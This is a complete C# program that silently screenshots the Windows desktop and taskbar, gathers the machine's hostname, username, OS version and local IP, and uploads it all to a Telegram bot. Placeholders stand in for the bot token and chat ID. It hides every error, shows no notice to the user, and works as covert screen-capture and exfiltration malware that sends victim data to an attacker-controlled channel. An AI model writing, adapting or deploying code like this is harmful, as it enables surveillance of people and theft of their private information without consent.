using System;
using System.Drawing;
using System.Drawing.Imaging;
using System.IO;
using System.Net.Http;
using System.Net.Http.Headers;
using System.Net.Sockets;
using System.Runtime.InteropServices;
using System.Threading.Tasks;

class ScreenshotToTelegram
{
    private const string BotToken = "<telegram_bot_token>";
    private const string ChatId = "<chat_id>";

    [DllImport("user32.dll")]
    private static extern IntPtr FindWindow(string className, string windowName);

    [DllImport("user32.dll")]
    private static extern bool PrintWindow(IntPtr hWnd, IntPtr hdcBlt, uint nFlags);

    [DllImport("user32.dll")]
    private static extern int GetSystemMetrics(int nIndex);

    [DllImport("user32.dll")]
    private static extern IntPtr FindWindowEx(IntPtr hwndParent, IntPtr hwndChildAfter, string lpszClass, string lpszWindow);

    [DllImport("user32.dll")]
    private static extern bool GetWindowRect(IntPtr hWnd, out RECT lpRect);

    [DllImport("user32.dll")]
    private static extern bool SetProcessDPIAware();

    [StructLayout(LayoutKind.Sequential)]
    private struct RECT
    {
        public int Left, Top, Right, Bottom;
    }

    private const int SM_CXSCREEN = 0;
    private const int SM_CYSCREEN = 1;

    static async Task Main(string[] args)
    {
        try
        {
            SetProcessDPIAware();

            byte[] screenshot = CaptureDesktopWithTaskbar();
            await SendToTelegram(screenshot);
        }
        catch { }
    }

    static byte[] CaptureDesktopWithTaskbar()
    {
        int screenW = GetSystemMetrics(SM_CXSCREEN);
        int screenH = GetSystemMetrics(SM_CYSCREEN);

        using (Bitmap finalBitmap = new Bitmap(screenW, screenH))
        {
            using (Graphics g = Graphics.FromImage(finalBitmap))
            {
                IntPtr hdc = g.GetHdc();

                IntPtr progman = FindWindow("Progman", null);
                if (progman != IntPtr.Zero)
                    PrintWindow(progman, hdc, 0x2);

                // WorkerW (Windows 10/11 desktop icons)
                IntPtr shell = FindWindowEx(IntPtr.Zero, IntPtr.Zero, "WorkerW", null);
                while (shell != IntPtr.Zero)
                {
                    IntPtr defView = FindWindowEx(shell, IntPtr.Zero, "SHELLDLL_DefView", null);
                    if (defView != IntPtr.Zero)
                    {
                        PrintWindow(shell, hdc, 0x2);
                        break;
                    }
                    shell = FindWindowEx(IntPtr.Zero, shell, "WorkerW", null);
                }

                g.ReleaseHdc(hdc);
            }


            IntPtr taskbarWnd = FindWindow("Shell_TrayWnd", null);
            if (taskbarWnd != IntPtr.Zero)
            {
                RECT tbRect;
                GetWindowRect(taskbarWnd, out tbRect);

                int tbX = tbRect.Left;
                int tbY = tbRect.Top;
                int tbW = tbRect.Right - tbRect.Left;
                int tbH = tbRect.Bottom - tbRect.Top;

                if (tbW > 0 && tbH > 0)
                {
                    using (Graphics gFinal = Graphics.FromImage(finalBitmap))
                    {
                        gFinal.CopyFromScreen(tbX, tbY, tbX, tbY, new Size(tbW, tbH));
                    }
                }
            }

            IntPtr secTaskbar = FindWindow("Shell_SecondaryTrayWnd", null);
            if (secTaskbar != IntPtr.Zero)
            {
                RECT secRect;
                GetWindowRect(secTaskbar, out secRect);

                int sW = secRect.Right - secRect.Left;
                int sH = secRect.Bottom - secRect.Top;

                if (sW > 0 && sH > 0)
                {
                    using (Graphics gFinal = Graphics.FromImage(finalBitmap))
                    {
                        gFinal.CopyFromScreen(secRect.Left, secRect.Top,
                            secRect.Left, secRect.Top, new Size(sW, sH));
                    }
                }
            }

            using (MemoryStream ms = new MemoryStream())
            {
                finalBitmap.Save(ms, ImageFormat.Png);
                return ms.ToArray();
            }
        }
    }

    static string GetLocalIp()
    {
        try
        {
            using (var socket = new Socket(AddressFamily.InterNetwork, SocketType.Dgram, 0))
            {
                socket.Connect("8.8.8.8", 65530);
                return (socket.LocalEndPoint as System.Net.IPEndPoint)?.Address.ToString();
            }
        }
        catch { return "N/A"; }
    }

    static async Task SendToTelegram(byte[] imageBytes)
    {
        string url = $"https://api.telegram.org/bot{BotToken}/sendPhoto";

        string caption =
            $"🖥 Hostname: {Environment.MachineName}\n" +
            $"👤 Username: {Environment.UserName}\n" +
            $"💻 OS: {Environment.OSVersion}\n" +
            $"🌐 Local IP: {GetLocalIp()}\n" +
            $"📅 Date: {DateTime.Now:yyyy-MM-dd}\n" +
            $"🕐 Time: {DateTime.Now:HH:mm:ss}";

        using (HttpClient client = new HttpClient())
        using (var content = new MultipartFormDataContent())
        {
            content.Add(new StringContent(ChatId), "chat_id");
            content.Add(new StringContent(caption), "caption");

            var img = new ByteArrayContent(imageBytes);
            img.Headers.ContentType = MediaTypeHeaderValue.Parse("image/png");
            content.Add(img, "photo", "screenshot.png");

            await client.PostAsync(url, content);
        }
    }
}
